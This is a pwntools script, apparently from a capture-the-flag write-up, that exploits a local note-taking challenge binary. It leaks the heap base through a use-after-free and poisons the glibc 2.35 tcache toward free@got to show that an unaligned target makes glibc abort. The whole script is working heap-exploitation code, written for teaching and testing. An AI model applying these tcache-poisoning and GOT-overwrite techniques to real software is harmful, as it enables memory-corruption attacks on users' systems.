#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Negative test kept as evidence for the writeup.

glibc 2.35's tcache fast path checks the pointer taken from
tcache->entries[tc_idx]:

    a51d3: mov    (%rdx,%rdi,8),%rax
    a51d7: test   $0xf,%al
    a51d9: jne    a5390          ; malloc_printerr("malloc(): unaligned ...")

free@got (0x404018) is only 8-byte aligned, so poisoning the tcache towards
free@got directly aborts with an "unaligned tcache chunk" error.  This is why
exp.py targets free@got - 8 = 0x404010 instead.
"""
import os

from pwn import *

HERE = os.path.dirname(os.path.abspath(__file__))
CHAL_DIR = os.path.abspath(os.path.join(HERE, "..", "src", "challenge"))
BIN = os.path.join(CHAL_DIR, "cloudnote")

context.update(arch="amd64", os="linux", log_level="info")

elf = ELF(BIN, checksec=False)
io = process(BIN, cwd=CHAL_DIR, stderr=STDOUT)


def create(idx, size, data):
    io.recvuntil(b"> ")
    io.sendline(b"1")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"size> ")
    io.sendline(str(size).encode())
    io.recvuntil(b"data> ")
    io.send(data)


def edit(idx, data):
    io.recvuntil(b"> ")
    io.sendline(b"2")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"data> ")
    io.send(data)


def show(idx, size):
    io.recvuntil(b"> ")
    io.sendline(b"3")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"content: ")
    return io.recvn(size)


def delete(idx):
    io.recvuntil(b"> ")
    io.sendline(b"4")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"note removed")


create(0, 0x4F0, b"A" * 0x4F0)
create(1, 0x18, b"B" * 0x18)
create(2, 0x18, b"C" * 0x18)
create(3, 0x18, b"D" * 0x18)
delete(0)
show(0, 0x4F0)
delete(2)
delete(3)
leak = show(2, 0x18)
heap_base = u64(leak[0:8]) << 12
d_addr = heap_base + 0x7E0
log.info("heap base = %#x, D = %#x", heap_base, d_addr)

# aim *directly* at free@got (0x404018): not 16-byte aligned
target = elf.got["free"]
log.info("poisoning towards free@got = %#x (only 8-byte aligned)", target)
edit(3, p64(target ^ (d_addr >> 12)) + p64(0) + p64(0))
create(5, 0x10, b"P" * 0x10)   # pops D, leaves free@got as tcache head

# next malloc() pops the fake chunk at free@got -> glibc aborts before 'data> '
io.recvuntil(b"> ")
io.sendline(b"1")
io.recvuntil(b"slot> ")
io.sendline(b"6")
io.recvuntil(b"size> ")
io.sendline(b"16")
out = io.recvrepeat(1.0).decode("latin-1", "replace")
print(out.strip())
assert "unaligned tcache chunk detected" in out, "expected an abort"
log.success("heap/glibc aborted as expected -> fake chunk must be 16-byte aligned")
io.close()
